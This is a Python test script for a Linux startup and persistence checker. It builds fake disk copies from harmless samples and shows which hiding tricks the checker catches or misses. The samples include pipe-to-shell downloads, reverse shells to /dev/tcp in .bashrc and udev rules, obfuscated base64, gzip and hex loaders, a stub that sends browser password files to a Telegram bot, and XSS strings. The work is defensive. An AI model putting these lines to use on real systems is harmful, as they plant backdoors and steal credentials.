#!/usr/bin/env python3
"""Tests the Linux checker with harmless, made-up samples. Each sample is a small copy of a Linux disk in a temporary folder.

Use --save-results to write results/results-linux.md, the list of what was caught, missed and wrongly flagged.
"""
import base64
import contextlib
import gzip
import hashlib
import io
import os
import shutil
import subprocess
import sys
import tempfile
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))
from linux import daily, judge, read, report  # noqa: E402

work = tempfile.mkdtemp(prefix='startup-trail-test-')
right = wrong = 0


def check(what, answer):
    global right, wrong
    if answer:
        right += 1
    else:
        wrong += 1
    print(f"  {'ok  ' if answer else 'FAIL'} {what}")


# --- Samples ----------------------------------------------------------------------------------------------------------

# The hidden "malware". If anything ever ran it, there would be a file, and one of the last tests looks for that file.
PROOF = os.path.join(work, 'it-ran.txt')
PAYLOAD = f'echo ran > {PROOF}; echo hello from the hidden script'
B64 = base64.b64encode(PAYLOAD.encode()).decode()
ZIPPED = base64.b64encode(gzip.compress(PAYLOAD.encode())).decode()
HEXED = ''.join(f'\\x{byte:02x}' for byte in PAYLOAD.encode())
ELF = b'\x7fELF' + bytes(200)
PASSWD = 'root:x:0:0:root:/root:/bin/bash\nbackup:x:34:34:backup:/var/backups:/usr/sbin/nologin\nsample:x:1000:1000::/home/sample:/bin/bash\n'
HOME = '/home/sample'
number = 0


def disk(files=None, links=None, modes=None):
    """Writes a small copy of a Linux disk and gives back what the checker reads from it."""
    global number
    number += 1
    root = os.path.join(work, f'disk{number}')
    for folder in '/root', '/var/backups', HOME, '/etc':
        os.makedirs(root + folder)
    for path, text in {'/etc/passwd': PASSWD, **(files or {})}.items():
        os.makedirs(os.path.dirname(root + path), exist_ok=True)
        with open(root + path, 'wb') as file:
            file.write(text if isinstance(text, bytes) else text.encode())
    for path, target in (links or {}).items():
        os.makedirs(os.path.dirname(root + path), exist_ok=True)
        os.symlink(target, root + path)
    for path, mode in (modes or {}).items():
        os.chmod(root + path, mode)
    pc = read.Pc(root)
    pc.read_all()
    return pc


def cron(line):
    return dict(files={'/var/spool/cron/crontabs/sample': line + '\n'})


def service(lines, more=None):
    return dict(files={'/etc/systemd/system/sample.service': f'[Unit]\nDescription=Sample\n[Service]\n{lines}\n[Install]\nWantedBy=multi-user.target\n', **(more or {})})


def program(exe, command, *handles, more=None):
    """A running program, the way Linux shows it in /proc."""
    return dict(files={'/proc/700/cmdline': command.replace(' ', '\0'), '/proc/700/comm': command.split()[0].rsplit('/', 1)[-1][:15], '/proc/700/status': 'Name: x\nTgid:\t700\nPPid:\t1\n', **(more or {})},
                links={'/proc/700/exe': exe, **{f'/proc/700/fd/{i}': handle for i, handle in enumerate(handles)}})


RAW = {'/proc/net/packet': 'sk RefCnt Type Proto Iface R Rmem User Inode\n0000 3 3 0003 2 1 0 0 5555\n'}
ONLINE = {'/proc/net/tcp': 'sl local rem st\n 0: 0100007F:1 08080808:01BB 01 0:0 0:0 0 1000 0 7777 1\n'}


def package(path, real, now=None):
    """A file that belongs to a package. If "now" is given, somebody swapped the file since."""
    return {'/var/lib/dpkg/info/sample.list': f'/.\n{path}\n', '/var/lib/dpkg/info/sample.md5sums': f'{hashlib.md5(real).hexdigest()}  {path[1:]}\n', path: now or real}


# Way to hide, disk, what should come out. The third column was written before the first run.
TRICKS = [
    ('Downloads and runs a script every minute (cron)', cron('* * * * * curl -s http://example.invalid/a | bash'), 'Alarm'),
    ('Scrambled command in a service', service(f'ExecStart=/bin/bash -c "echo {B64} | base64 -d | bash"'), 'Alarm, read'),
    ('The same, packed with gzip first', service(f'ExecStart=/bin/bash -c "echo {ZIPPED} | base64 -d | gunzip | bash"'), 'Alarm, read'),
    ('Command written as hex numbers', cron(f"@reboot printf '{HEXED}' | sh"), 'Alarm, read'),
    ('Command written backwards', cron(f"@reboot echo '{PAYLOAD[::-1]}' | rev | bash"), 'Alarm, read'),
    ('Scrambled command in the settings of a service', service(f'Environment=DATA={B64}\nExecStart=/bin/sh -c "echo $DATA | base64 -d | sh"'), 'Alarm, read'),
    ('Script in a temporary folder at each start', dict(files={'/etc/cron.d/sample': '@reboot root /var/tmp/run.sh\n', '/var/tmp/run.sh': '#!/bin/sh\nsleep 1\n'}), 'Look closer'),
    ('Back door in .bashrc', dict(files={f'{HOME}/.bashrc': 'alias ll="ls -l"\n(bash -i >& /dev/tcp/192.0.2.1/443 0>&1 &)\n'}), 'Alarm'),
    ('Back door when a device is plugged in (udev)', dict(files={'/etc/udev/rules.d/99-x.rules': 'ACTION=="add", RUN+="/bin/bash -c \'bash -i >& /dev/tcp/192.0.2.1/443 0>&1\'"\n'}), 'Alarm'),
    ('Download in the welcome message (motd)', dict(files={'/etc/update-motd.d/99-x': '#!/bin/sh\ncurl -fsSL http://example.invalid/a -o /tmp/a\ncat /tmp/a | sh\n'}), 'Alarm'),
    ('Download when a desktop starts', dict(files={f'{HOME}/.config/autostart/x.desktop': '[Desktop Entry]\nExec=sh -c "wget -qO- http://example.invalid/a | sh"\n'}), 'Alarm'),
    ('Download hook in the software installer (apt)', dict(files={'/etc/apt/apt.conf.d/99x': 'APT::Update::Pre-Invoke {"curl -s http://example.invalid/a | sh";};\n'}), 'Alarm'),
    ('Steals saved passwords and sends them to a chat bot', dict(files={f'{HOME}/.config/autostart/x.desktop': f'Exec=python3 {HOME}/.local/share/sync.py\n', f'{HOME}/.local/share/sync.py': 'import urllib.request\nfiles = ["Login Data", "key4.db"]\nurl = "https://api.telegram.org/bot0/sendDocument"\n'}), 'Alarm'),
    ('Code in every program (ld.so.preload)', dict(files={'/etc/ld.so.preload': '/usr/lib/libselect.so\n'}), 'Look closer'),
    ('Code in every program of one person (LD_PRELOAD)', dict(files={f'{HOME}/.profile': 'export LD_PRELOAD=/var/tmp/libx.so\n'}), 'Look closer'),
    ('Swapped part of the sign-in (PAM)', dict(files=package('/usr/lib/x86_64-linux-gnu/security/pam_unix.so', b'real', b'swapped')), 'Alarm'),
    ('Extra part in the sign-in (PAM)', dict(files={**package('/usr/lib/x86_64-linux-gnu/security/pam_unix.so', b'real'), '/usr/lib/x86_64-linux-gnu/security/pam_sys.so': b'extra'}), 'Look closer'),
    ('Sign-in hands the password to a script', dict(files={'/etc/pam.d/common-auth': 'auth optional pam_exec.so quiet expose_authtok /usr/local/bin/log.sh\n'}), 'Look closer'),
    ('Swapped SSH server', dict(files=package('/usr/sbin/sshd', b'real', b'swapped')), 'Alarm'),
    ('Key for an account that nobody uses', dict(files={'/var/backups/.ssh/authorized_keys': 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISAMPLE x@y\n'}), 'Look closer'),
    ('Reads the keyboard, from a normal folder', program(f'{HOME}/.local/bin/notes', f'{HOME}/.local/bin/notes', '/dev/input/event3'), 'Look closer'),
    ('Reads the keyboard, from a temporary folder', program('/tmp/notes', '/tmp/notes', '/dev/input/event3'), 'Alarm'),
    ('Pretends to be a part of the kernel', program('/usr/local/bin/x', '[kworker/0:1]'), 'Alarm'),
    ('Runs from memory without a file', program('/memfd:x (deleted)', 'x'), 'Look closer'),
    ('Deleted its own file', program('/dev/shm/x (deleted)', '/dev/shm/x'), 'Alarm'),
    ('Waits for a secret sign in the network traffic', program('/usr/local/sbin/helper', '/usr/local/sbin/helper', 'socket:[5555]', more=RAW), 'Look closer'),
    ('Mines cryptocurrency from a hidden folder', cron('*/5 * * * * /var/tmp/.font/xmrig -o stratum+tcp://pool.example.invalid:3333'), 'Alarm'),
    ('Copy of a tool that makes anybody administrator', dict(files={'/tmp/.b': ELF}, modes={'/tmp/.b': 0o4755}), 'Alarm'),
    ('Collected passwords in a hidden log', dict(files={'/var/log/.ICE-unix': 'x'}), 'Look closer'),
    ('Nothing that is typed gets saved', dict(links={f'{HOME}/.bash_history': '/dev/null'}), 'Look closer'),
    ('A pasted "I am not a robot" command', dict(files={f'{HOME}/.bash_history': "bash -c 'wget -qO /tmp/a http://example.invalid' # I am not a robot: 4821\n"}), 'Alarm'),
    ('Encrypted script with the password somewhere else', cron('@reboot openssl enc -d -aes-256-cbc -in /usr/local/share/a.bin -pass file:/usr/local/share/b > /usr/local/bin/c'), 'Missed'),
    ('A program with a harmless name in the home folder', dict(files={f'{HOME}/.config/autostart/x.desktop': f'Exec={HOME}/.local/bin/gnome-helper\n', f'{HOME}/.local/bin/gnome-helper': ELF}), 'Missed'),
    ('A new part of the kernel', dict(files={'/etc/modules-load.d/x.conf': 'netfilter_helper\n'}), 'Missed'),
]

BASHRC = '''# ~/.bashrc: executed by bash(1) for non-login shells.
case $- in *i*) ;; *) return;; esac
HISTCONTROL=ignoreboth
[ -x /usr/bin/lesspipe ] && eval "$(SHELL=/bin/sh lesspipe)"
test -r ~/.dircolors && eval "$(dircolors -b ~/.dircolors)" || eval "$(dircolors -b)"
alias alert='notify-send --urgency=low "$(history|tail -n1|sed -e '\\''s/^\\s*[0-9]\\+\\s*//'\\'')"'
export NVM_DIR="$HOME/.nvm"
[ -s "$NVM_DIR/nvm.sh" ] && \\. "$NVM_DIR/nvm.sh"
eval "$(starship init bash)"
. "$HOME/.cargo/env"
'''
INNOCENT = [
    ('The .bashrc of Ubuntu with a few developer tools', dict(files={f'{HOME}/.bashrc': BASHRC}), 'Normal'),
    ('SSH server', service('Environment=SSHD_OPTS=\nExecStartPre=/usr/sbin/sshd -t\nExecStart=/usr/sbin/sshd -D $SSHD_OPTS\nExecReload=/bin/kill -HUP $MAINPID'), 'Normal'),
    ('Docker', service('ExecStart=/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock'), 'Normal'),
    ('Certificate renewal', dict(files={'/etc/cron.d/certbot': "0 */12 * * * root test -x /usr/bin/certbot -a \\! -d /run/systemd/system && perl -e 'sleep int(rand(43200))' && certbot -q renew\n"}), 'Normal'),
    ('Daily backup', cron('30 2 * * * rsync -a --delete /home/sample/Documents/ /mnt/backup/ > /dev/null 2>&1'), 'Normal'),
    ('A web page that is asked every five minutes', cron('*/5 * * * * curl -fsS https://status.example.invalid/ping/123 > /dev/null'), 'Look closer'),
    ('The desktop reads the keyboard', program('/usr/lib/xorg/Xorg', '/usr/lib/xorg/Xorg -core :0', '/dev/input/event3'), 'Normal'),
    ('NetworkManager looks at the traffic', program('/usr/sbin/NetworkManager', '/usr/sbin/NetworkManager --no-daemon', 'socket:[5555]', more=RAW), 'Normal'),
    ('A program that was just updated', program('/usr/bin/python3.12 (deleted)', '/usr/bin/python3 /usr/bin/networkd-dispatcher'), 'Normal'),
    ('An AppImage', program('/tmp/.mount_ObsidiXy/obsidian', '/tmp/.mount_ObsidiXy/obsidian', 'socket:[7777]', more=ONLINE), 'Normal'),
    ('A program of a developer that is online', program(f'{HOME}/.nvm/versions/node/v24.0.0/bin/node', 'node server.js', 'socket:[7777]', more=ONLINE), 'Normal'),
    ('A sign-in key of a person', dict(files={f'{HOME}/.ssh/authorized_keys': 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISAMPLE x@y\n'}), 'Normal'),
    ('An untouched part of the sign-in', dict(files=package('/usr/lib/x86_64-linux-gnu/security/pam_unix.so', b'real')), 'Normal'),
    ('An installer from the internet, typed last year', dict(files={f'{HOME}/.bash_history': 'cd projects\ncurl -LsSf https://example.invalid/install.sh | sh\n'}), 'Look closer'),
    ('Showing somebody your public key', dict(files={f'{HOME}/.bash_history': 'cat ~/.ssh/id_ed25519.pub\n'}), 'Normal'),
    ('A list that blocks adverts', dict(files={'/etc/hosts': '127.0.0.1 localhost\n0.0.0.0 ads.example.invalid\n'}), 'Normal'),
    ('Normal files in /tmp', dict(files={'/tmp/.X0-lock': '1', '/tmp/notes.txt': 'x', '/tmp/build': ELF}, modes={'/tmp/build': 0o755}), 'Normal'),
]


def run_samples(title, samples):
    print(f'\n{title}')
    rows = []
    for what, parts, expected in samples:
        found = judge.find_trouble(disk(**parts))
        level = found[0]['level'] if found else 'Missed' if samples is TRICKS else 'Normal'
        has_read = any('hello from the hidden script' in step['text'] and step['kind'] == 'layer' for one in found for step in one['steps'])
        rows.append((what, level, has_read))
        check(f'{level + (", read" if has_read else ""):<18} {what}', level + (', read' if has_read else '') == expected)
    return rows


def live(name, start, clue):
    """Starts a harmless "sleep" in a strange way on this real Linux, and looks whether the checker sees it."""
    running = start()
    try:
        time.sleep(0.5)
        pc = read.Pc()
        pc.read_running()
        entry = next((entry for entry in pc.entries if entry.get('pid') == running.pid), None)
        ids = [one['id'] for one in judge.find_clues(judge.trail(entry), entry)] if entry else []
        check(f'{name}: {", ".join(ids) or "not seen"}', clue in ids)
        return pc
    finally:
        running.kill()
        running.wait()


def main():
    caught = run_samples('Ways to hide', TRICKS)
    flagged = run_samples('Innocent things', INNOCENT)

    print('\nReal programs on this Linux')
    sleep = shutil.which('sleep')
    live('A name from the kernel', lambda: subprocess.Popen(['[kworker/0:9]', '30'], executable=sleep), 'fake-kernel')
    odd = tempfile.mkdtemp(prefix='startup-trail-', dir='/dev/shm')
    try:
        copy = shutil.copy(sleep, os.path.join(odd, 'sleep'))

        def deleted():
            started = subprocess.Popen([copy, '30'])
            os.remove(copy)
            return started
        live('A program that deleted itself', deleted, 'deleted')
    finally:
        shutil.rmtree(odd)

    def from_memory():
        handle = os.memfd_create('sample', 0)
        with open(sleep, 'rb') as file:
            os.write(handle, file.read())
        started = subprocess.Popen(['sample', '30'], executable=f'/proc/self/fd/{handle}', pass_fds=[handle])
        os.close(handle)
        return started
    pc = live('A program without a file', from_memory, 'memory-only')
    check('Normal threads are not taken for hidden programs', not any('unlisted' in entry['facts'] for entry in pc.entries))
    check('The checker leaves itself out', not any(entry.get('pid') == os.getpid() for entry in pc.entries))

    print('\nDisks made to cause trouble')
    root = os.path.join(work, 'pipe')
    os.makedirs(root + '/etc/cron.d')
    os.mkfifo(root + '/etc/cron.d/wait')
    os.symlink('/etc/cron.d/loop', root + '/etc/cron.d/loop')
    start = time.time()
    pc = read.Pc(root)
    pc.read_all()
    check('A pipe or a link that leads to itself does not stop it', time.time() - start < 10)
    bomb = base64.b64encode(gzip.compress(bytes(50_000_000))).decode()
    start = time.time()
    for text in bomb, 'a' * 400_000, 'curl ' * 80_000, '/dev/' * 80_000, "'+'" * 80_000, '\\x41' * 80_000, 'chrome ' * 50_000, 'nc ' * 100_000, '| ' * 100_000:
        judge.find_trouble(disk(**cron('@reboot ' + text)))
    seconds = time.time() - start
    check(f'Long and strange texts are done within 30 seconds ({seconds:.1f})', seconds < 30)

    print('\nReport')
    evil = disk(**cron(f'@reboot curl http://example.invalid/<script>alert(1)</script> | bash; echo {B64} | base64 -d | sh'))
    evil.entries[-1]['name'] = '<img src=x onerror=alert(2)>\x1b[2J'
    evil.unread.append('/closed')
    page = report.build(evil, judge.find_trouble(evil), None)
    check('Web code in a name is shown as text, not run', '<script' not in page and '<img' not in page and '&lt;script&gt;' in page)
    check('Addresses of malware can\'t be clicked', 'hxxp://example.invalid' in page and 'http://example' not in page)
    check('The report has the hidden script in it', 'hello from the hidden script' in page)
    check('A place that could not be read is in the report', '/closed' in page)
    check('Signs that could steer the terminal are taken out', '\x1b' not in report.one_line(evil.entries[-1]['name']) and '\x1b' not in page)
    target, link = os.path.join(work, 'target'), os.path.join(work, 'link')
    report.write(target, 'mine')
    os.symlink(target, link)
    report.write(link, 'new')
    check('A planted link does not make it write somewhere else', open(target).read() == 'mine' and open(link).read() == 'new')
    check('Only the owner can read the report', os.stat(link).st_mode & 0o077 == 0 or work.startswith('/mnt/'))

    print('\nSnapshot and daily check')
    file = os.path.join(work, 'snapshot.json')
    before = disk(**cron('@reboot /usr/bin/true --password S3cretKey'))
    check('No snapshot yet is not an error', report.compare(before, file) is None)
    report.write(file, report.snapshot(before))
    same = report.compare(before, file)
    check('The same PC has nothing new', not (same['New'] or same['Changed'] or same['Gone']))
    check('The snapshot holds no commands', 'S3cretKey' not in open(file).read())
    after = disk(files={'/var/spool/cron/crontabs/sample': '@reboot /usr/bin/false\n', f'{HOME}/.profile': 'umask 022\n'})
    change = report.compare(after, file)
    check('New and changed are told apart', len(change['New']) == 1 and len(change['Changed']) == 1 and not change['Gone'])
    report.write(file, '{"Made": "2026-')
    try:
        report.compare(before, file)
        check('A damaged snapshot is an error, not "nothing new"', False)
    except SystemExit as error:
        check('A damaged snapshot is an error, not "nothing new"', "can't be read" in str(error))
    seen = os.path.join(work, 'seen.json')
    found = judge.find_trouble(evil)
    check('The daily check reports a thing once', len(daily.news(found, seen)) == len(found) > 0 and not daily.news(found, seen))
    with contextlib.redirect_stdout(io.StringIO()) as said:
        daily.tell(found, 'page', seen)
    check('And then stays quiet', said.getvalue() == '')

    print('\nOld software')

    def versions(version):
        pc = disk(files={'/var/lib/dpkg/status': f'Package: xz-utils\nStatus: install ok installed\nVersion: {version}\n\n'})
        return [spot['cve'] for spot in pc.weak_spots]
    check('The xz with the back door is found', versions('5.6.1-1') == ['CVE-2024-3094'])
    check('The repaired xz is fine', versions('5.6.1+really5.4.5-1ubuntu0.2') == [] and versions('5.8.1-1') == [])

    print('\nSafety')
    check('Nothing ran the hidden script', not os.path.exists(PROOF))
    subprocess.run(['sh', '-c', PAYLOAD], stdout=subprocess.DEVNULL)
    check('The hidden script does work, so the test above means something', os.path.exists(PROOF))

    count = {level: sum(row[1] == level for row in caught) for level in ('Alarm', 'Look closer', 'Missed')}
    wrongly = {level: sum(row[1] == level for row in flagged) for level in ('Alarm', 'Look closer', 'Normal')}
    print(f"\nWays to hide: {count['Alarm']} alarms, {count['Look closer']} worth a look, {count['Missed']} missed, of {len(caught)}. "
          f"Innocent things: {wrongly['Alarm']} alarms and {wrongly['Look closer']} worth a look, of {len(flagged)}.")
    print(f'Tests: {right} right, {wrong} wrong.')

    if '--save-results' in sys.argv:
        lines = ['# What it catches and what it misses on Linux', '', 'Written by `python3 tests/run_tests_linux.py --save-results`. The samples are made up and harmless.', '',
                 '| | Alarm | Look closer | Nothing |', '|---|---|---|---|',
                 f"| {len(caught)} ways to hide | {count['Alarm']} | {count['Look closer']} | {count['Missed']} |",
                 f"| {len(flagged)} innocent things | {wrongly['Alarm']} | {wrongly['Look closer']} | {wrongly['Normal']} |", '',
                 '## Ways to hide', '', '| Way | Result |', '|---|---|', *(f'| {what} | {level} |' for what, level, _ in caught), '',
                 '## Innocent things', '', '| Thing | Result |', '|---|---|', *(f"| {what} | {'Nothing' if level == 'Normal' else level} |" for what, level, _ in flagged)]
        with open(os.path.join(HERE, '..', 'results', 'results-linux.md'), 'w', encoding='utf-8', newline='\n') as out:
            out.write('\n'.join(lines) + '\n')
    return 1 if wrong else 0


if __name__ == '__main__':
    try:
        sys.exit(main())
    finally:
        shutil.rmtree(work)
